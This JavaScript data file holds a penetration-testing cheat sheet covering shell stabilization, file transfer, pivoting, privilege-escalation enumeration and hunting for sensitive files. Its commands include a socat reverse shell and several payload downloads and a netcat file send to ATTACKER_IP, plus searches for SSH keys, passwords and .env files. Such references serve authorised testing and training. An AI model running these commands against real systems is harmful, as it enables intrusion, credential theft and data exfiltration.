export const cheatsheetData = [
  {
    id: 'tty-upgrade',
    title: 'Upgrade to Full TTY',
    category: 'Post-Exploitation',
    tags: ['tty', 'pty', 'interactive', 'stabilize'],
    entries: [
      {
        title: 'Python PTY Method',
        code: `# Step 1: Spawn PTY
python3 -c 'import pty;pty.spawn("/bin/bash")'

# Step 2: Background the shell
# Press Ctrl+Z

# Step 3: Set raw terminal
stty raw -echo; fg

# Step 4: Reset terminal
reset

# Step 5: Set terminal type
export TERM=xterm

# Step 6: Get rows/cols (optional)
stty rows <rows> columns <cols>`,
      },
      {
        title: 'Socat Method (Listener Side)',
        code: `# Listener:
socat file:\`tty\`,raw,echo=0 TCP-LISTEN:4444

# Target:
socat TCP:ATTACKER_IP:4444 EXEC:/bin/sh,pty,stderr,setsid,sigint,sane`,
      },
      {
        title: 'rlwrap + stty Method',
        code: `# Listener:
rlwrap nc -lvnp 4444

# After getting shell:
export TERM=xterm
stty rows 38 columns 116`,
      },
    ],
  },
  {
    id: 'file-transfer',
    title: 'File Transfer Methods',
    category: 'Post-Exploitation',
    tags: ['transfer', 'download', 'upload', 'http', 'ftp'],
    entries: [
      {
        title: 'Python HTTP Server',
        code: `# On attacker (serve files):
python3 -m http.server 8080

# On target (download):
wget http://ATTACKER_IP:8080/file.sh
curl http://ATTACKER_IP:8080/file.sh -o file.sh`,
      },
      {
        title: 'Netcat Transfer',
        code: `# On receiver:
nc -lvp 4444 > received_file

# On sender:
nc ATTACKER_IP 4444 < file_to_send`,
      },
      {
        title: 'SCP Transfer',
        code: `# Upload to target:
scp file.txt user@target:/tmp/file.txt

# Download from target:
scp user@target:/tmp/file.txt ./file.txt`,
      },
      {
        title: 'PowerShell Download',
        code: `# Download file:
powershell -c "Invoke-WebRequest -Uri 'http://ATTACKER_IP/file.exe' -OutFile 'C:\\temp\\file.exe'"

# Or using WebClient:
powershell -c "(New-Object Net.WebClient).DownloadFile('http://ATTACKER_IP/file.exe','C:\\temp\\file.exe')"`,
      },
    ],
  },
  {
    id: 'port-forwarding',
    title: 'Port Forwarding',
    category: 'Networking',
    tags: ['port', 'forward', 'tunnel', 'pivot', 'chisel'],
    entries: [
      {
        title: 'SSH Local Port Forward',
        code: `# Forward local port to remote service:
ssh -L 8080:target:80 user@pivot

# Dynamic SOCKS proxy:
ssh -D 1080 user@pivot`,
      },
      {
        title: 'Chisel',
        code: `# On attacker (server):
chisel server --reverse --port 8000

# On target (client - forward port):
chisel client ATTACKER_IP:8000 R:8080:127.0.0.1:80`,
      },
      {
        title: 'Socat Redirect',
        code: `# Simple port forward:
socat TCP-LISTEN:8080,fork TCP:target:80`,
      },
    ],
  },
  {
    id: 'privilege-escalation',
    title: 'Privilege Escalation Checks',
    category: 'Post-Exploitation',
    tags: ['privilege', 'escalation', 'suid', 'sudo', 'linpeas'],
    entries: [
      {
        title: 'Linux Enumeration',
        code: `# System info:
uname -a
cat /etc/os-release
cat /etc/issue

# Current user:
id
whoami
sudo -l

# SUID binaries:
find / -perm -4000 -type f 2>/dev/null

# Writable files:
find / -writable -type f 2>/dev/null

# Capabilities:
getcap -r / 2>/dev/null

# Crontabs:
cat /etc/crontab
ls -la /etc/cron*`,
      },
      {
        title: 'Windows Enumeration',
        code: `# System info:
systeminfo
hostname

# Current user:
whoami /all

# Network:
ipconfig /all
route print
netstat -ano

# Running services:
tasklist /SVC

# Installed software:
wmic product get name

# AlwaysInstallElevated:
reg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer
reg query HKCU\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer`,
      },
    ],
  },
  {
    id: 'reverse-shell-stabilize',
    title: 'Reverse Shell Stabilization',
    category: 'Shells',
    tags: ['stabilize', 'upgrade', 'interactive', 'shell'],
    entries: [
      {
        title: 'Python Method',
        code: `python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
reset
export TERM=xterm`,
      },
      {
        title: 'echo Method',
        code: `# Background and set terminal:
export TERM=xterm
stty rows 38 columns 116`,
      },
    ],
  },
  {
    id: 'useful-commands',
    title: 'Useful One-Liners',
    category: 'General',
    tags: ['commands', 'oneliners', 'useful', 'general'],
    entries: [
      {
        title: 'Spawn TTY Shell',
        code: `# Python
python3 -c 'import pty;pty.spawn("/bin/bash")'

# Perl
perl -e 'exec "/bin/sh";'

# Ruby
exec "/bin/sh"

# Lua
os.execute('/bin/sh')

# Vi
:!sh`,
      },
      {
        title: 'Find Sensitive Files',
        code: `# Find passwords in files:
grep -r "password" /etc/ 2>/dev/null
grep -r "password" /var/ 2>/dev/null

# Find SSH keys:
find / -name "id_rsa" 2>/dev/null
find / -name "authorized_keys" 2>/dev/null

# Find .env files:
find / -name ".env" 2>/dev/null

# Find database files:
find / -name "*.db" -o -name "*.sqlite" 2>/dev/null`,
      },
      {
        title: 'Network Discovery',
        code: `# Internal network scan:
for i in {1..254}; do (ping -c 1 192.168.1.$i | grep "bytes from" &); done

# ARP table:
arp -a

# Open ports (local):
ss -tlnp
netstat -tlnp`,
      },
    ],
  },
];
